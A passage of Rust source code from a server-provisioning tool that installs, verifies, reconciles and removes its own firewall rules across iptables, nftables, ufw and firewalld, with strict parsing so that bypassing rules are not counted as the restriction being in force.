        .filter(|st| !steps.iter().any(|s| s.argv == st.argv))
        .map(|st| st.argv.clone())
        .collect();
    // C-02: retained plan files must land BEFORE the live steps
    // that read them (iptables-restore --noflush <file>,
    // nft -f <file>): writing them after run_steps replayed the
    // pre-removal full set live while the registry recorded the
    // retained set. Registry still persists after live success,
    // so a live failure retries from the old registry (the plan
    // files alone do not claim the removal happened).
    if let Some(plan) = &retained_plan {
        let mut tx = Tx::begin(root)?;
        let r = (|| -> io::Result<()> {
            for (rel, content) in &plan.files {
                tx.write(rel, content.as_bytes(), 0o600)?;
            }
            Ok(())
        })();
        match r {
            Ok(()) => tx.commit()?,
            Err(e) => {
                return Err(err_with_rollback(e, tx.rollback()));
            }
        }
    }
    run_steps(exec, &steps, "firewall remove")?;
    // M14: pending rows gated out above stay journalled.
    for st in &pending_replay {
        if gated_out.contains(&st.argv)
            || st
                .journal_as
                .as_ref()
                .is_some_and(|j| gated_out.contains(j))
        {
            if let Some(row) = pending_row("post", st) {
                if !kept_other.contains(&row) {
                    kept_other.push(row);
                }
            }
        }
    }

    let mut tx = Tx::begin(root)?;
    let mut changed = Vec::new();
    let r = (|| -> io::Result<()> {
        match &retained_plan {
            Some(plan) => {
                for (rel, content) in &plan.files {
                    tx.write(rel, content.as_bytes(), 0o600)?;
                    changed.push(rel.clone());
                }
            }
            None => {
                if !retained.restricted() {
                    let plan = generate(backend, &removed);
                    for (rel, _) in &plan.files {
                        tx.delete(rel)?;
                        changed.push(rel.clone());
                        if let Some(name) = rel.strip_prefix("etc/ddr/fw/") {
                            tx.delete(&format!("etc/ddr/.tx/fw/{name}"))?;
                        }
                    }
                }
            }
        }
        if retained.port_sources.is_empty() && reg.allow_rows.is_empty() && kept_other.is_empty() {
            tx.delete(REGISTRY_REL)?;
        } else {
            tx.write(
                REGISTRY_REL,
                registry_text_rows(backend, &retained, &reg.allow_rows, &kept_other).as_bytes(),
                0o600,
            )?;
        }
        changed.push(REGISTRY_REL.into());
        Ok(())
    })();
    match r {
        Ok(()) => {
            tx.commit()?;
            Ok(changed)
        }
        Err(e) => Err(err_with_rollback(e, tx.rollback())),
    }
}

/// R2-3 + S3-1 + R4-1: `-S ABOX` proves presence only if,
/// per restricted port/proto, the generated unconditional DROP
/// is reached before anything that could let traffic past it.
/// S3-1 recognised only source restriction, so an iface/dest/
/// sport/conntrack-restricted DROP, a foreign `-j OTHER` /
/// `-g OTHER` ahead of the DROP, and (nft) a drop in a later
/// chain all read as present while the restriction was
/// bypassed. Now a rule counts only in exact generated shape
/// (allowlist ACCEPT with a non-/0 source, ssh ACCEPT, DROP,
/// trailing RETURN); any other ABOX rule ahead of the DROP --
/// extra match tokens, unknown verdict, jump/goto -- replays
/// (restore flushes the chain, so replay is idempotent and
/// removes the foreign rule) rather than blessing it.
#[derive(PartialEq)]
enum FwRule<'a> {
    /// Source-restricted ACCEPT (the allowlist itself), with
    /// its source set for registry comparison (v230 C6).
    Allow(&'a str, u16, Vec<String>),
    /// Unconditional ACCEPT (generated ssh shape).
    Accept(&'a str, u16),
    Drop(&'a str, u16),
    /// RETURN or anything unrecognised: traffic may leave the
    /// chain / be accepted elsewhere before the DROP.
    Other,
}

/// Normalise a source spelling for set comparison: host =
/// /32|/128, CIDR masked. Backends echo host sources with an
/// explicit prefix (iptables) or bare (nft); registry stores
/// the canonical_source form. Unparseable = None (never equal).
fn norm_source(s: &str) -> Option<String> {
    canonical_source(s).ok().map(|c| match c.split_once('/') {
        Some((addr, p)) => {
            let max = if addr.contains(':') { "128" } else { "32" };
            if p == max {
                addr.to_string()
            } else {
                c
            }
        }
        None => c,
    })
}

fn fw_present(rules: &[FwRule], allowed: &[(u16, Vec<String>)], ssh_ports: &[u16]) -> bool {
    allowed.iter().all(|(port, sources)| {
        let want: Vec<String> = sources.iter().filter_map(|s| norm_source(s)).collect();
        ["tcp", "udp"].iter().all(|proto| {
            for rule in rules {
                match rule {
                    // v230 C6: an Allow counts only if every one
                    // of its sources is in the registry set for
                    // this port. A wide ACCEPT (0.0.0.0/1 pair)
                    // ahead of the DROP is a bypass, not presence.
                    FwRule::Allow(rp, rd, srcs) if rp == proto && rd == port => {
                        if srcs.is_empty()
                            || !srcs
                                .iter()
                                .all(|src| norm_source(src).is_some_and(|n| want.contains(&n)))
                        {
                            return false;
                        }
                    }
                    FwRule::Allow(_, _, _) => {}
                    FwRule::Accept(rp, rd) => {
                        // Generated ssh accept: tcp, ssh port.
                        // Any other unconditional ACCEPT ahead of
                        // the DROP bypasses that port/proto; an
                        // ACCEPT for an unrelated port does not.
                        if rp == proto
                            && rd == port
                            && !(*proto == "tcp" && ssh_ports.contains(port))
                        {
                            return false;
                        }
                    }
                    FwRule::Drop(rp, rd) if rp == proto && rd == port => return true,
                    FwRule::Drop(_, _) => {}
                    FwRule::Other => return false,
                }
            }
            false
        })
    })
}

/// Exact generated iptables shape, as `-S` prints it:
/// `-A ABOX -p <proto> [-s <src>] [-m <proto>] --dport <port>
/// -j ACCEPT|DROP`, or `-A ABOX -j RETURN`. Any extra token
/// (iface, dest, sport, conntrack, comment, negation, range)
/// or a jump/goto target is Other.
fn iptables_rule(toks: &[&str]) -> FwRule<'static> {
    // Leak-free: proto is interned to a &'static str below.
    let mut proto: Option<&'static str> = None;
    let mut dport: Option<u16> = None;
    let mut src: Option<&str> = None;
    let mut verdict: Option<&str> = None;
    let mut i = 2; // skip `-A ABOX`
    while i < toks.len() {
        match toks[i] {
            "-p" => {
                proto = match toks.get(i + 1) {
                    Some(&"tcp") => Some("tcp"),
                    Some(&"udp") => Some("udp"),
                    _ => return FwRule::Other,
                };
                i += 2;
            }
            "-m" => {
                // `-S` spells the proto match out (`-m tcp`);
                // any other match module is a restriction the
                // generated shape never carries.
                match toks.get(i + 1) {
                    Some(&"tcp") | Some(&"udp") => i += 2,
                    _ => return FwRule::Other,
                }
            }
            "-s" => {
                src = toks.get(i + 1).copied();
                if src.is_none() {
                    return FwRule::Other;
                }
                i += 2;
            }
            "--dport" => {
                dport = toks.get(i + 1).and_then(|v| v.parse::<u16>().ok());
                if dport.is_none() {
                    return FwRule::Other;
                }
                i += 2;
            }
            "-j" => {
                verdict = toks.get(i + 1).copied();
                if verdict.is_none() || i + 2 != toks.len() {
                    return FwRule::Other;
                }
                i += 2;
            }
            _ => return FwRule::Other,
        }
    }
    match (proto, dport, verdict) {
        (Some(p), Some(d), Some("DROP")) if src.is_none() => FwRule::Drop(p, d),
        (Some(p), Some(d), Some("ACCEPT")) => match src {
            None => FwRule::Accept(p, d),
            Some(s) if s != "0.0.0.0/0" && s != "::/0" => FwRule::Allow(p, d, vec![s.to_string()]),
            Some(_) => FwRule::Accept(p, d),
        },
        (None, None, Some("RETURN")) if src.is_none() => FwRule::Other,
        _ => FwRule::Other,
    }
}

fn iptables_chain_present(out: &str, allowed: &[(u16, Vec<String>)], ssh_ports: &[u16]) -> bool {
    let mut rules: Vec<FwRule> = Vec::new();
    for l in out.lines() {
        let toks: Vec<&str> = l.split_whitespace().collect();
        if toks.first() != Some(&"-A") || toks.get(1) != Some(&"ABOX") {
            continue;
        }
        rules.push(iptables_rule(&toks));
    }
    fw_present(&rules, allowed, ssh_ports)
}

/// R6-1: exact generated nft rule line, as `nft list table
/// inet abox` prints it inside `chain input` (two-space indent
/// stripped by the caller):
/// `[ip|ip6 saddr { <addr>[, <addr>]* } ]<tcp|udp> dport
/// (<port>|{ <port>[, <port>]* }) <accept|drop>`
/// plus the one generated comment, ` comment "abox-ssh"`, on
/// the ssh tcp accept only. Anything else -- any other
/// comment (a comment can impersonate the chain header),
/// extra match dimensions, jump/goto/return/reject, odd
/// spacing/punctuation, non-canonical addresses/ports -- is
/// not the generated shape and yields None (not present).
fn nft_addr_ok(addr: &str, v6: bool) -> bool {
    let (ip_text, prefix) = match addr.split_once('/') {
        Some((ip, p)) => {
            if p.is_empty()
                || p.len() > 3
                || !p.bytes().all(|b| b.is_ascii_digit())
                || (p.len() > 1 && p.starts_with('0'))
            {
                return false;
            }
            match p.parse::<u32>() {
                Ok(n) => (ip, Some(n)),
                Err(_) => return false,
            }
        }
        None => (addr, None),
    };
    let Ok(ip) = ip_text.parse::<IpAddr>() else {
        return false;
    };
    // Canonical spelling only, family must match, and a /0
    // source is unconditional, not an allowlist.
    ip.is_ipv6() == v6
        && ip.to_string() == ip_text
        && prefix != Some(0)
        && !prefix.is_some_and(|p| p > if v6 { 128 } else { 32 })
}

fn nft_rule_exact(line: &str) -> Option<Vec<FwRule<'static>>> {
    let mut rest = line;
    let mut allow = false;
    let mut srcs: Vec<String> = Vec::new();
    // Generated set form, or the bare single-address form nft
    // may print for a one-element source.
    for (family, v6) in [("ip6 saddr ", true), ("ip saddr ", false)] {
        if let Some(r) = rest.strip_prefix(family) {
            if let Some(set) = r.strip_prefix("{ ") {
                let close = set.find(" } ")?;
                if set[..close].is_empty() || !set[..close].split(", ").all(|a| nft_addr_ok(a, v6))
                {
                    return None;
                }
                srcs = set[..close].split(", ").map(str::to_string).collect();
                rest = &set[close + 3..];
            } else {
                let (addr, r2) = r.split_once(' ')?;
                if !nft_addr_ok(addr, v6) {
                    return None;
                }
                srcs = vec![addr.to_string()];
                rest = r2;
            }
            allow = true;
            break;
        }
    }
    let proto: &'static str = if let Some(r) = rest.strip_prefix("tcp dport ") {
        rest = r;
        "tcp"
    } else {
        rest = rest.strip_prefix("udp dport ")?;
        "udp"
    };
    let parse_port = |t: &str| -> Option<u16> {
        if t.is_empty()
            || t.len() > 5
            || !t.bytes().all(|b| b.is_ascii_digit())
            || (t.len() > 1 && t.starts_with('0'))
        {
            return None;
        }
        match t.parse::<u16>() {
            Ok(0) | Err(_) => None,
            Ok(n) => Some(n),
        }
    };
    let mut ports: Vec<u16> = Vec::new();
    if let Some(r) = rest.strip_prefix("{ ") {
        let close = r.find(" } ")?;
        for t in r[..close].split(", ") {
            ports.push(parse_port(t)?);
        }
        rest = &r[close + 3..];
    } else {
        let (t, r) = rest.split_once(' ')?;
        ports.push(parse_port(t)?);
        rest = r;
    }
    if ports.is_empty() {
        return None;
    }
    let (verdict, comment) = match rest {
        "accept" => ("accept", false),
        "drop" => ("drop", false),
        "accept comment \"abox-ssh\"" if proto == "tcp" && !allow && ports.len() == 1 => {
            ("accept", true)
        }
        _ => return None,
    };
    match (verdict, allow, comment) {
        ("drop", false, false) => Some(ports.iter().map(|p| FwRule::Drop(proto, *p)).collect()),
        ("accept", true, false) => Some(
            ports
                .iter()
                .map(|p| FwRule::Allow(proto, *p, srcs.clone()))
                .collect(),
        ),
        // The only generated unconditional accept carries the
        // abox-ssh comment; a bare accept is foreign.
        ("accept", false, true) => Some(ports.iter().map(|p| FwRule::Accept(proto, *p)).collect()),
        _ => None,
    }
}

/// R6-1 fail-closed presence: the whole `nft list table inet
/// abox` output must be exactly the generated shape, line for
/// line -- table head, `chain input {`, the exact base-chain
/// header, exact generated rule lines, closing braces, EOF.
/// A dormant table (`flags dormant`), a comment impersonating
/// the header, an extra chain/set/rule, an unknown line, or
/// any spacing drift means the restriction is not proven in
/// force: not present, replay runs. Rule ports must also be
/// the restricted ports (ssh tcp accept excepted), so a
/// foreign accept/drop for an unrelated port cannot ride
/// along as "present".
fn nft_chain_present(out: &str, allowed: &[(u16, Vec<String>)], ssh_ports: &[u16]) -> bool {
    let ports: Vec<u16> = allowed.iter().map(|(p, _)| *p).collect();
    let lines: Vec<&str> = out.lines().collect();
    // nft prints one tab per level; the space scheme is the
    // same content at one/two spaces. Either scheme must be
    // consistent across every line -- mixed indent is unknown.
    let (chain_line, rule_indent, close_line) = if lines.get(1) == Some(&"\tchain input {") {
        ("\tchain input {", "\t\t", "\t}")
    } else {
        (" chain input {", "  ", " }")
    };
    if lines.len() < 5
        || lines[0] != "table inet abox {"
        || lines[1] != chain_line
        || lines[2] != format!("{rule_indent}type filter hook input priority -10; policy accept;")
        || lines[lines.len() - 2] != close_line
        || lines[lines.len() - 1] != "}"
    {
        return false;
    }
    let mut rules: Vec<FwRule> = Vec::new();
    for line in &lines[3..lines.len() - 2] {
        let Some(body) = line.strip_prefix(rule_indent) else {
            return false;
        };
        if body.starts_with([' ', '\t']) {
            return false;
        }
        let Some(parsed) = nft_rule_exact(body) else {
            return false;
        };
        for rule in &parsed {
            let ok = match rule {
                FwRule::Allow(_, p, _) | FwRule::Drop(_, p) => ports.contains(p),
                // The only generated unconditional accept is
                // the ssh tcp accept (comment shape enforced
                // in nft_rule_exact; port checked here).
                FwRule::Accept(proto, p) => *proto == "tcp" && ssh_ports.contains(p),
                FwRule::Other => false,
            };
            if !ok {
                return false;
            }
        }
        rules.extend(parsed);
    }
    fw_present(&rules, allowed, ssh_ports)
}

/// M14 probe reconciliation: iptables/nft rules do not survive
/// reboot (ufw/firewalld persist themselves). The per-minute
/// probe calls this; a missing ABOX chain/table or INPUT jump
/// replays the persisted rules file. Present = no-op. Returns
/// notes; errors are notes too (probe must not die on fw).
pub fn fw_reconcile(root: &Path, exec: &mut dyn Executor) -> Vec<String> {
    let mut notes = Vec::new();
    let Ok(Some(text)) = read_registry_text(root) else {
        return notes;
    };
    let reg = parse_registry(&text);
    if reg.port_sources.is_empty() {
        return notes;
    }
    let rooted = |rel: &str| -> String {
        if root == Path::new("/") {
            format!("/{rel}")
        } else {
            root.join(rel).display().to_string()
        }
    };
    match reg.backend {
        Some(FwBackend::Nftables) => {
            // Table existence alone is not presence: a flushed
            // table / emptied chain still lists. The registry
            // names restricted ports, so the live chain must
            // still carry a drop rule (sweep-v210).
            let allowed: Vec<(u16, Vec<String>)> = reg
                .port_sources
                .iter()
                .filter(|(_, s)| !s.is_empty())
                .map(|(p, s)| (*p, s.clone()))
                .collect();
            let present = exec
                .run_status(&["nft", "list", "table", "inet", "abox"], b"")
                .map(|(ok, out)| ok && nft_chain_present(&out, &allowed, &reg.ssh_ports))
                .unwrap_or(false);
            if !present {
                let f = rooted("etc/ddr/fw/abox.nft");
                match exec.run(&["nft", "-f", &f]) {
                    Ok(()) => notes.push(
                        "probe: nft table inet abox missing (reboot?); replayed etc/ddr/fw/abox.nft (M14)"
                            .into(),
                    ),
                    Err(e) => notes.push(format!(
                        "probe: nft table missing and replay FAILED ({e}); specified-IP restriction NOT in force (M14)"
                    )),
                }
            }
        }
        Some(b @ FwBackend::Iptables(_)) => {
            let (v4, v6, v4r, v6r) = b.iptables_bins();
            for (bin, restore, rel) in [
                (v4, v4r, "etc/ddr/iptables.v4"),
                (v6, v6r, "etc/ddr/iptables.v6"),
            ] {
                if bin == v6 && !ipv6_enabled(root) {
                    continue;
                }
                let allowed: Vec<(u16, Vec<String>)> = reg
                    .port_sources
                    .iter()
                    .filter(|(_, s)| !s.is_empty())
                    .map(|(p, s)| (*p, s.clone()))
                    .collect();
                let chain = exec
                    .run_status(&[bin, "-S", "ABOX"], b"")
                    .map(|(ok, out)| ok && iptables_chain_present(&out, &allowed, &reg.ssh_ports))
                    .unwrap_or(false);
                // Jump existence is not enough (N-02): an
                // ACCEPT head-inserted before the jump bypasses
                // the chain. Present means first INPUT rule.
                let jump = exec
                    .run_status(&[bin, "-S", "INPUT"], b"")
                    .map(|(ok, out)| {
                        ok && out
                            .lines()
                            .find(|l| l.starts_with("-A INPUT"))
                            .map(str::trim)
                            == Some("-A INPUT -j ABOX")
                    })
                    .unwrap_or(false);
                if chain && jump {
                    continue;
                }
                let f = rooted(rel);
                let replay = exec.run(&[restore, "--noflush", &f]).and_then(|()| {
                    let steps = rooted_steps(root, &abox_jump_steps(bin));
                    run_steps(exec, &steps, "fw reconcile")
                });
                match replay {
                    Ok(()) => notes.push(format!(
                        "probe: {bin} ABOX chain/jump missing (reboot?); replayed {rel} (M14)"
                    )),
                    Err(e) => notes.push(format!(
                        "probe: {bin} ABOX missing and replay FAILED ({e}); specified-IP restriction NOT in force (M14)"
                    )),
                }
            }
        }
        _ => {}
    }
    notes
}

/// Full-uninstall firewall cleanup (live OpenRC verification
/// 2026-12-16): remove every registry-owned rule -- specified-IP
/// restrictions via remove_firewall_live, plus the allowPort
/// ACCEPT rows that remove_firewall_live deliberately retains.
/// Without this, full uninstall left A-Box ACCEPT rules in INPUT
/// after the cores and state were gone. Registry absent = nothing
/// owned, nothing touched.
pub fn remove_all_firewall_live(root: &Path, exec: &mut dyn Executor) -> io::Result<Vec<String>> {
    let Some(text) = read_registry_text(root)? else {
        return Ok(vec!["firewall: no A-Box registry; nothing removed".into()]);
    };
    let reg = parse_registry(&text);
    // A missing header backend must not abandon the allow rows:
    // each row names the backend that installed it. Only the
    // specified-IP set needs one backend for the whole set; if
    // that is unprovable, warn for those rows and still process
    // every allow row (ds73).
    let mut notes = Vec::new();
    let mut failures: Vec<String> = Vec::new();
    // M14: pending journal is processed even with no
    // port_sources (previously skipped, then uninstall deleted
    // the registry and stale rules became untrackable).
    let has_pending = reg.other_rows.iter().any(|r| is_pending_row(r));
    if !reg.port_sources.is_empty() || has_pending {
        if let Some(backend) = reg.backend {
            let spec = FwSpec::new(&[], &[])?;
            notes.extend(remove_firewall_live(root, backend, &spec, exec)?);
            if backend == FwBackend::Ufw {
                // The abox-ssh allow is deliberately kept (deleting
                // it under an active default-deny ufw locks SSH
                // out); name the residue instead of leaving it
                // silent (live v199 verification).
                notes.push(
                    "firewall: ufw abox-ssh allow kept (SSH lockout guard); remove manually with `ufw delete allow <ssh-port>/tcp` if unwanted"
                        .into(),
                );
            }
        } else {
            notes.push(
                "firewall: specified-IP rules left (registry backend unknown; cannot prove ownership)"
                    .into(),
            );
        }
    }
    for row in &reg.allow_rows {
        let parts: Vec<&str> = row.split('|').collect();
        if parts.len() != 5 || parts[0] != "allow" {
            continue;
        }
        let (spec, proto) = (parts[2], parts[3]);
        if normalize_port_spec(spec).is_err() || !matches!(proto, "tcp" | "udp") {
            notes.push(format!("firewall: skipped malformed allow row {row}"));
            continue;
        }
        // The row names the backend that installed it; the
        // registry header backend moves with the latest
        // specified-IP apply (deploy allowPort on iptables-nft,
        // later ufw specified-IP, uninstall then deleted via
        // ufw and left the INPUT ACCEPT rules -- live v199).
        let Some(row_backend) = FwBackend::parse(parts[1]).or(reg.backend) else {
            notes.push(format!(
                "firewall: skipped allow row {row} (unknown backend; cannot prove ownership)"
            ));
            continue;
        };
        match row_backend {
            FwBackend::Iptables(_) => {
                let (v4, v6, _, _) = row_backend.iptables_bins();
                let comment = format!("A-Box-{spec}-{proto}");
                for bin in [v4, v6] {
                    if bin == v6 && !ipv6_enabled(root) {
                        continue;
                    }
                    let rule = [
                        "INPUT",
                        "-p",
                        proto,
                        "--dport",
                        spec,
                        "-m",
                        "comment",
                        "--comment",
                        &comment,
                        "-j",
                        "ACCEPT",
                    ];
                    let mut check = vec![bin, "-C"];
                    check.extend_from_slice(&rule);
                    if matches!(exec.run_status(&check, b""), Ok((true, _))) {
                        let mut del = vec![bin, "-D"];
                        del.extend_from_slice(&rule);
                        exec.run(&del)?;
                        notes.push(format!("firewall: removed {spec}/{proto} ({bin})"));
                    }
                }
            }
            FwBackend::Ufw => {
                // --force like every other ufw delete here:
                // without it ufw prompts on stdin (empty in
                // the executor) and the rule survives while
                // the note claims removal (sweep-v210).
                let argv = [
                    "ufw", "--force", "delete", "allow", "proto", proto, "from", "any", "to",
                    "any", "port", spec,
                ];
                match exec.run(&argv) {
                    Ok(_) => notes.push(format!("firewall: removed {spec}/{proto} (ufw)")),
                    Err(e) if is_not_exist_error(&e) => {
                        notes.push(format!("firewall: {spec}/{proto} already absent (ufw)"))
                    }
                    Err(e) => failures.push(format!("ufw delete {spec}/{proto} failed: {e}")),
                }
            }
            FwBackend::Firewalld => {
                // Check both removals (ds73): ignoring the result
                // claimed "removed" while a runtime/permanent
                // rule stayed open. NOT_ENABLED is the only
                // idempotent success; anything else is a failure
                // reported after every row was attempted.
                let fw_spec = spec.replace(':', "-");
                let mut removed_any = false;
                for argv in [
                    vec![
                        "firewall-cmd".to_string(),
                        format!("--remove-port={fw_spec}/{proto}"),
                    ],
                    vec![
                        "firewall-cmd".to_string(),
                        "--permanent".to_string(),
                        format!("--remove-port={fw_spec}/{proto}"),
                    ],
                ] {
                    let refs: Vec<&str> = argv.iter().map(|s| s.as_str()).collect();
                    match exec.run(&refs) {
                        Ok(()) => removed_any = true,
                        Err(e) if is_not_exist_error(&e) => {}
                        Err(e) => failures.push(format!(
                            "firewalld remove {spec}/{proto} ({}) failed: {e}",
                            if argv.len() > 2 {
                                "permanent"
                            } else {
                                "runtime"
                            }
                        )),
                    }
                }
                if removed_any {
                    notes.push(format!("firewall: removed {spec}/{proto} (firewalld)"));
                } else if failures
                    .iter()
                    .all(|f| !f.contains(&format!("remove {spec}/{proto}")))
                {
                    notes.push(format!(
                        "firewall: {spec}/{proto} already absent (firewalld)"
                    ));
                }
            }
            FwBackend::Nftables => {
                notes.push(format!(
                    "firewall: allow {spec}/{proto} on nftables left (allowPort never installs there)"
                ));
            }
        }
    }
    if failures.is_empty() {
        Ok(notes)
    } else {
        Err(io::Error::other(format!(
            "firewall cleanup incomplete: {}",
            failures.join("; ")
        )))
    }
}

// ---------------------------------------------------------------- Detect

#[derive(Debug)]
pub struct FwDetect {
    pub backend: Option<FwBackend>,
    pub notes: Vec<String>,
}

/// Backend order mirrors Bash firewall_backend(): active ufw >
/// running firewalld > native nftables > iptables (variant probed
/// from `iptables --version`: "(nf_tables)" / "(legacy)").
/// Bash normalize_port_spec: "443" or a range "20000:20100"
/// ("20000-20100" accepted, canonicalised to colon form).
pub fn normalize_port_spec(raw: &str) -> io::Result<String> {
    let bad = || {
        io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("bad port spec {raw:?}"),
        )
    };
    let parse = |s: &str| -> io::Result<u16> {
        if s.is_empty() || !s.bytes().all(|b| b.is_ascii_digit()) {
            return Err(bad());
        }
        s.parse::<u16>().ok().filter(|p| *p > 0).ok_or_else(bad)
    };
    let t = raw.trim();
    if let Some((lo, hi)) = t.split_once(':').or_else(|| t.split_once('-')) {
        let (lo, hi) = (parse(lo)?, parse(hi)?);
        if lo > hi {
            return Err(bad());
        }
        Ok(if lo == hi {
            lo.to_string()
        } else {
            format!("{lo}:{hi}")
        })
    } else {
        Ok(parse(t)?.to_string())
    }
}

/// True when `needle` occurs in `hay` as a bounded token: the
/// bytes either side (when present) are not token characters
/// (alphanumeric, `_`, `:`, `-`, `.`), so "443/tcp" matches in
/// "443/tcp ALLOW" and "443/tcp (v6) ALLOW" but not inside
/// "8443/tcp" or the range "20000:20443/tcp".
fn contains_bounded(hay: &str, needle: &str) -> bool {
    fn token_byte(b: u8) -> bool {
        b.is_ascii_alphanumeric() || matches!(b, b'_' | b':' | b'-' | b'.')
    }
    let (h, n) = (hay.as_bytes(), needle.as_bytes());
    if n.is_empty() || n.len() > h.len() {
        return false;
    }
    hay.match_indices(needle).any(|(i, _)| {
        let before_ok = i == 0 || !token_byte(h[i - 1]);
        let after = i + n.len();
        let after_ok = after == h.len() || !token_byte(h[after]);
        before_ok && after_ok
    })
}

/// Does a normalized port spec ("443" / "20000:20100") cover port?
fn port_spec_covers(spec: &str, port: u16) -> bool {
    match spec.split_once(':') {
        Some((lo, hi)) => {
            let (Ok(lo), Ok(hi)) = (lo.parse::<u16>(), hi.parse::<u16>()) else {
                return false;
            };
            (lo..=hi).contains(&port)
        }
        None => spec.parse::<u16>() == Ok(port),
    }
}

/// Deploy-time port opening (Bash allowPort + save_firewall_rules):
/// open each (spec, proto) on the detected backend and record
/// ownership in the native registry, preserving existing rows.
/// Native nftables refuses (Bash fw2_nft die). ufw: a foreign
/// same-spec rule is never adopted (ufw allow would rewrite its
/// comment and a later uninstall would delete the admin's rule).
/// iptables: check-then-insert INPUT ACCEPT with A-Box comment,
/// v4 always, v6 when the host has IPv6. firewalld: runtime +
/// permanent add-port; a pre-existing foreign port (runtime or
/// permanent list-ports) is likewise never adopted. Ownership
/// rows persist BEFORE the live steps (ds73, mirroring
/// apply_firewall_live): a mid-batch failure or crash leaves a
/// registry record uninstall/retry can act on, never an orphan
/// open port with no owner.
pub fn allow_ports_live(
    root: &Path,
    backend: FwBackend,
    allows: &[(String, String)],
    exec: &mut dyn Executor,
) -> io::Result<Vec<String>> {
    // v230 C3: recover crashed journals before reading state.
    crate::tx::recover(root)?;
    if backend == FwBackend::Nftables {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            "native nftables backend: allowPort refused (Bash fw2_nft); open ports manually or switch backend",
        ));
    }
    // Read (and N31-validate) the registry BEFORE any live step:
    // a symlinked registry must refuse the batch up front, not
    // after the firewall was already mutated.
    let existing_registry = read_registry_text(root)?.unwrap_or_default();
    let mut norm: Vec<(String, String)> = Vec::new();
    for (spec, proto) in allows {
        if proto != "tcp" && proto != "udp" {
            return Err(io::Error::new(
                io::ErrorKind::InvalidInput,
                format!("bad proto {proto:?}"),
            ));
        }
        let s = normalize_port_spec(spec)?;
        if !norm.contains(&(s.clone(), proto.clone())) {
            norm.push((s, proto.clone()));
        }
    }
    let reg = parse_registry(&existing_registry);
    if backend == FwBackend::Ufw && !norm.is_empty() {
        // Foreign-rule guard, fail-closed (ds73): any status line
        // for the spec/proto without our comment refuses the whole
        // batch pre-mutation -- and so does a status query that
        // fails or reports inactive (inactive hides existing
        // rules), because ownership then cannot be proven.
        let status = match exec.run_status(&["ufw", "status"], b"") {
            Ok((true, status)) if status.to_ascii_lowercase().contains("status: active") => status,
            Ok((_, status)) => {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidData,
                    format!(
                        "ufw: cannot prove rule ownership (status not active: {:?}); refusing allowPort",
                        status.lines().next().unwrap_or("")
                    ),
                ));
            }
            Err(e) => {
                return Err(io::Error::new(
                    e.kind(),
                    format!("ufw: status query failed ({e}); refusing allowPort"),
                ));
            }
        };
        for (spec, proto) in &norm {
            let needle = format!("{spec}/{proto}");
            for line in status.lines() {
                // Bounded match: plain contains() lets a foreign
                // 8443/tcp (or 20000:20443/tcp range) masquerade
                // as 443/tcp and block a legitimate open.
                if contains_bounded(line, &needle)
                    && line.to_ascii_uppercase().contains("ALLOW")
                    && !contains_bounded(line, &format!("A-Box-{spec}-{proto}"))
                {
                    return Err(io::Error::new(
                        io::ErrorKind::InvalidData,
                        format!("ufw: foreign rule already allows {needle}; refusing to adopt it"),
                    ));
                }
            }
        }
    }
    if backend == FwBackend::Firewalld && !norm.is_empty() {
        // Foreign-rule guard, fail-closed (ds73): tolerated
        // ALREADY_ENABLED used to adopt an admin's pre-opened
        // port and uninstall then removed it. A port already in
        // runtime or permanent list-ports refuses unless our
        // registry row already owns it (idempotent re-apply /
        // retry after a partial batch). Query failure refuses.
        let unowned: Vec<&(String, String)> = norm
            .iter()
            .filter(|(spec, proto)| {
                !reg.allow_rows
                    .contains(&format!("allow|firewalld|{spec}|{proto}|rule"))
            })
            .collect();
        if !unowned.is_empty() {
            for argv in [
                vec!["firewall-cmd", "--list-ports"],
                vec!["firewall-cmd", "--permanent", "--list-ports"],
            ] {
                let listed = match exec.run_status(&argv, b"") {
                    Ok((true, out)) => out,
                    Ok((false, out)) => {
                        return Err(io::Error::other(format!(
                            "firewalld: {} failed ({out}); refusing allowPort",
                            argv.join(" ")
                        )));
                    }
                    Err(e) => {
                        return Err(io::Error::new(
                            e.kind(),
                            format!(
                                "firewalld: {} failed ({e}); refusing allowPort",
                                argv.join(" ")
                            ),
                        ));
                    }
                };
                for (spec, proto) in &unowned {
                    let needle = format!("{}/{proto}", spec.replace(':', "-"));
                    if listed.split_whitespace().any(|t| t == needle) {
                        return Err(io::Error::new(
                            io::ErrorKind::InvalidData,
                            format!(
                                "firewalld: foreign rule already allows {needle}; refusing to adopt it"
                            ),
                        ));
                    }
                }
            }
        }
    }
    let mut steps: Vec<FwStep> = Vec::new();
    // Specified-IP interplay (N-02): opening a restricted port
    // must never bypass the restriction. iptables: re-assert the
    // ABOX jump at INPUT 1 first (an old head-inserted ACCEPT may
    // sit in front of it), and the ACCEPT below APPENDS, so the
    // chain's DROP wins for non-listed sources. firewalld: ensure
    // the -40 drop exists and revoke legacy +100 drops before
    // --add-port. ufw: the prepended deny already shadows an
    // appended allow.
    let restricted_overlap: Vec<u16> = reg
        .port_sources
        .keys()
        .copied()
        .filter(|port| norm.iter().any(|(spec, _)| port_spec_covers(spec, *port)))
        .collect();
    if !restricted_overlap.is_empty() {
        match backend {
            FwBackend::Iptables(_) => {
                let (v4, v6, _, _) = backend.iptables_bins();
                for bin in [v4, v6] {
                    if bin == v6 && !ipv6_enabled(root) {
                        continue;
                    }
                    steps.extend(abox_jump_steps(bin));
                }
            }
            FwBackend::Firewalld => {
                let overlap_map: std::collections::BTreeMap<u16, Vec<String>> = restricted_overlap
                    .iter()
                    .filter_map(|p| reg.port_sources.get(p).map(|s| (*p, s.clone())))
                    .collect();
                if let Ok(overlap) = FwSpec::from_port_sources(&overlap_map, &[22]) {
                    for r in firewalld_rich_rules(&overlap) {
                        if !r.contains(" drop") {
                            continue;
                        }
                        steps.push(
                            FwStep::new(&["firewall-cmd", &format!("--add-rich-rule={r}")])
                                .tolerated_already_enabled(),
                        );
                        steps.push(
                            FwStep::new(&[
                                "firewall-cmd",
                                "--permanent",
                                &format!("--add-rich-rule={r}"),
                            ])
                            .tolerated_already_enabled(),
                        );
                    }
                    steps.extend(firewalld_legacy_drop_removes(&overlap));
                }
            }
            FwBackend::Ufw => {
                // v230 C7: re-assert the restriction before the
                // appended allow. Registry/live divergence (ufw
                // flushed externally) previously opened the port
                // to the world. Prepend deny first (fail-closed
                // instant), then prepend source allows with a
                // reassert comment so they land ABOVE the deny
                // even when the originals still exist below it
                // (ufw skips exact duplicates instead of moving
                // them). One extra copy set at most; generate_
                // remove deletes both copies.
